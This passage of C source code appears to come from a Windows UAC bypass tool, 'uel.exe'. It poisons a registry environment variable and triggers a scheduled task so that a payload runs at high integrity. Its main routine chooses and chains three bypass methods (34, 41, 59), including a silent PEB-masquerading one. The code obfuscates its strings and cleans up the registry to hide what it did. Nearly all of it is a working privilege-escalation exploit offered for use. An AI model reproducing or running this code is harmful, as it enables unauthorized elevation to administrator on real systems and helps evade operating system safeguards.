        BroadcastEnvironmentChange(szKey);

        hr = CoCreateInstance(&CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER,
            &IID_ITaskService, (void**)&svc);
        if (FAILED(hr)) {
            wprintf(L"    [-] m34 svc create failed 0x%lx\n", hr);
            break;
        }

        {
            VARIANT vEmpty;
            VariantInit(&vEmpty);
            hr = svc->lpVtbl->Connect(svc, vEmpty, vEmpty, vEmpty, vEmpty);
        }
        if (FAILED(hr)) {
            wprintf(L"    [-] m34 connect failed 0x%lx\n", hr);
            break;
        }

        bFolder = SysAllocString(szTaskFolder);
        bName = SysAllocString(szTaskName);
        bUser = SysAllocString(L"");

        hr = svc->lpVtbl->GetFolder(svc, bFolder, &folder);
        if (FAILED(hr)) {
            wprintf(L"    [-] m34 folder not found 0x%lx\n", hr);
            break;
        }

        hr = folder->lpVtbl->GetTask(folder, bName, &task);
        if (FAILED(hr)) {
            wprintf(L"    [-] m34 task not found 0x%lx (unsupported OS)\n", hr);
            break;
        }

        {
            VARIANT vParams;
            vParams.vt = VT_NULL; /* VT_ERROR/DISP_E_PARAMNOTFOUND rejected with E_INVALIDARG on direct vtbl call */

            hr = task->lpVtbl->RunEx(task, vParams,
                TASK_RUN_IGNORE_CONSTRAINTS, 0, bUser, &running);
        }

        if (FAILED(hr)) {
            wprintf(L"    [-] m34 RunEx failed 0x%lx\n", hr);
            break;
        }

        /* give the engine time to expand windir and launch the payload */
        Sleep(4000);

        wprintf(L"    [+] m34 task triggered\n");
        bResult = TRUE;

    } while (FALSE);

    /* cleanup: restore or remove the poisoned value */
    if (fEnvSet && hEnv) {
        if (fHadOrig)
            RegSetValueExW(hEnv, szValue, 0, dwType, (const BYTE*)szOrig, cbOrig);
        else
            RegDeleteValueW(hEnv, szValue);
        BroadcastEnvironmentChange(szKey);
    }

    if (running) running->lpVtbl->Release(running);
    if (task) task->lpVtbl->Release(task);
    if (folder) folder->lpVtbl->Release(folder);
    if (svc) svc->lpVtbl->Release(svc);
    if (bFolder) SysFreeString(bFolder);
    if (bName) SysFreeString(bName);
    if (bUser) SysFreeString(bUser);
    if (hEnv) RegCloseKey(hEnv);

    RtlSecureZeroMemory(szPoison, sizeof(szPoison));
    RtlSecureZeroMemory(szTaskFolder, sizeof(szTaskFolder));
    RtlSecureZeroMemory(szTaskName, sizeof(szTaskName));

    return bResult;
}

/* ================= system info ================= */

static DWORD GetBuildNumber(VOID)
{
    RTL_OSVERSIONINFOEXW vi;
    RtlSecureZeroMemory(&vi, sizeof(vi));
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (pRtlGetVersion && NT_SUCCESS(pRtlGetVersion(&vi)))
        return vi.dwBuildNumber;
    return 0;
}

static DWORD QueryPolicyDword(const unsigned char *encName, int nameLen, DWORD defaultValue)
{
    HKEY hKey = NULL;
    WCHAR szKey[64], szName[32];
    DWORD value = defaultValue, cb = sizeof(DWORD), type = 0;

    decw(szKey, s_polkey, S_POLKEY_LEN);
    decw(szName, encName, nameLen);

    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, szKey, 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        if (RegQueryValueExW(hKey, szName, NULL, &type, (LPBYTE)&value, &cb) != ERROR_SUCCESS ||
            type != REG_DWORD)
        {
            value = defaultValue;
        }
        RegCloseKey(hKey);
    }

    RtlSecureZeroMemory(szKey, sizeof(szKey));
    RtlSecureZeroMemory(szName, sizeof(szName));
    return value;
}

static TOKEN_ELEVATION_TYPE GetOwnElevationType(VOID)
{
    HANDLE hToken = NULL;
    TOKEN_ELEVATION_TYPE tet = TokenElevationTypeDefault;
    DWORD cb = 0;

    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        GetTokenInformation(hToken, TokenElevationType, &tet, sizeof(tet), &cb);
        CloseHandle(hToken);
    }
    return tet;
}

/*
* Reliable "are we high IL right now" check. TokenElevationType alone is
* misleading: network/ssh logons of admins get an unfiltered full token that
* reports TokenElevationTypeDefault while already being elevated.
*/
static BOOL IsCurrentProcessElevated(VOID)
{
    HANDLE hToken = NULL;
    TOKEN_ELEVATION te;
    DWORD cb = 0;
    BOOL bElevated = FALSE;

    RtlSecureZeroMemory(&te, sizeof(te));
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        if (GetTokenInformation(hToken, TokenElevation, &te, sizeof(te), &cb))
            bElevated = (te.TokenIsElevated != 0);
        CloseHandle(hToken);
    }
    return bElevated;
}

/* ================= entry ================= */

static void PrintUsage(VOID)
{
    wprintf(L"usage: uel.exe [-m 34|41|59] [\"command\"]\n");
    wprintf(L"  no command -> interactive elevated cmd window\n");
    wprintf(L"  command    -> run <command> at high IL\n");
    wprintf(L"  -m         -> force method (testing)\n");
}

int wmain(int argc, wchar_t **argv)
{
    int forceMethod = 0;
    int argi = 1;
    LPCWSTR userCmd = NULL;
    DWORD build, consent, enableLua;
    TOKEN_ELEVATION_TYPE tet;
    WCHAR szSystemDir[MAX_PATH];
    WCHAR szCmdPath[MAX_PATH * 2];
    WCHAR szCmdLine[MAX_PATH * 4];
    WCHAR szParams[MAX_PATH * 4];
    BOOL bOk = FALSE;

    if (argc >= 2 && wcscmp(argv[1], L"-m") == 0) {
        if (argc < 3) {
            PrintUsage();
            return 1;
        }
        forceMethod = _wtoi(argv[2]);
        argi = 3;
    }
    if (argc > argi)
        userCmd = argv[argi];
    else if (argc == 2 && argv[1][0] == L'-' && forceMethod == 0) {
        PrintUsage();
        return 1;
    }

    if (!ResolveNtApi()) {
        wprintf(L"[-] ntdll resolve failed\n");
        return 1;
    }

    build = GetBuildNumber();
    tet = GetOwnElevationType();
    enableLua = QueryPolicyDword(s_enablelua, S_ENABLELUA_LEN, 1);
    consent = QueryPolicyDword(s_consent, S_CONSENT_LEN, 5);

    wprintf(L"[*] build %lu, LUA=%lu, consent=%lu (%s)\n",
        build, enableLua, consent,
        consent == 2 ? L"AlwaysNotify" : L"default/lower");

    GetSystemDirectoryW(szSystemDir, MAX_PATH);
    {
        WCHAR szCmdExe[12];
        decw(szCmdExe, s_cmdexe, S_CMDEXE_LEN);
        _snwprintf(szCmdPath, RTL_NUMBER_OF(szCmdPath), L"%s\\%s", szSystemDir, szCmdExe);
        RtlSecureZeroMemory(szCmdExe, sizeof(szCmdExe));
    }

    if (userCmd) {
        _snwprintf(szParams, RTL_NUMBER_OF(szParams), L"/c %s", userCmd);
        _snwprintf(szCmdLine, RTL_NUMBER_OF(szCmdLine), L"%s /c %s", szCmdPath, userCmd);
    }
    else {
        szParams[0] = 0;
        _snwprintf(szCmdLine, RTL_NUMBER_OF(szCmdLine), L"%s", szCmdPath);
    }

    /* already elevated: no bypass needed (covers split-token Full AND
       unfiltered network/ssh tokens that report ElevationType=Default).
       Skipped when -m forces a method, so forced testing works from
       already-elevated contexts too. */
    if (!forceMethod && IsCurrentProcessElevated()) {
        STARTUPINFOW si;
        PROCESS_INFORMATION pi;
        RtlSecureZeroMemory(&si, sizeof(si));
        RtlSecureZeroMemory(&pi, sizeof(pi));
        si.cb = sizeof(si);
        wprintf(L"[*] already high IL, spawning directly\n");
        if (CreateProcessW(NULL, szCmdLine, NULL, NULL, FALSE,
            CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi))
        {
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return 0;
        }
        wprintf(L"[-] direct spawn failed %lu\n", GetLastError());
        return 1;
    }

    /* medium IL + not a split-token admin: no UAC bypass applies.
       Skipped in forced mode for testing from any context. */
    if (!forceMethod && tet != TokenElevationTypeLimited) {
        wprintf(L"[-] current user is not a split-token admin (type=%d), aborting\n", (int)tet);
        return 1;
    }

    if (!forceMethod && enableLua == 0) {
        wprintf(L"[-] UAC disabled by policy but token is limited, unsupported state\n");
        return 1;
    }

    CoInitializeEx(NULL, COINIT_APARTMENTTHREADED | COINIT_DISABLE_OLE1DDE);

    if (forceMethod) {
        wprintf(L"[*] forced method %d\n", forceMethod);
        switch (forceMethod) {
        case 34: bOk = TryMethod34(userCmd); break;
        case 41: bOk = TryMethod41(szCmdPath, userCmd ? szParams : NULL); break;
        case 59: bOk = TryMethod59(szCmdLine); break;
        default: wprintf(L"[-] unknown method\n"); break;
        }
    }
    else if (consent == 2) {
        wprintf(L"[*] AlwaysNotify detected -> method 34 (only compatible)\n");
        bOk = TryMethod34(userCmd);
    }
    else {
        wprintf(L"[*] default UAC -> method 41 first (PEB-masqueraded, silent)\n");
        bOk = TryMethod41(szCmdPath, userCmd ? szParams : NULL);
        if (!bOk) {
            wprintf(L"[*] m41 failed, falling back to method 59\n");
            bOk = TryMethod59(szCmdLine);
        }
        if (!bOk) {
            wprintf(L"[*] m59 failed, last resort method 34\n");
            bOk = TryMethod34(userCmd);
        }
    }

    CoUninitialize();

    wprintf(bOk ? L"[+] done, elevated cmd launched\n" : L"[-] all methods exhausted, failed\n");
    return bOk ? 0 : 1;
}
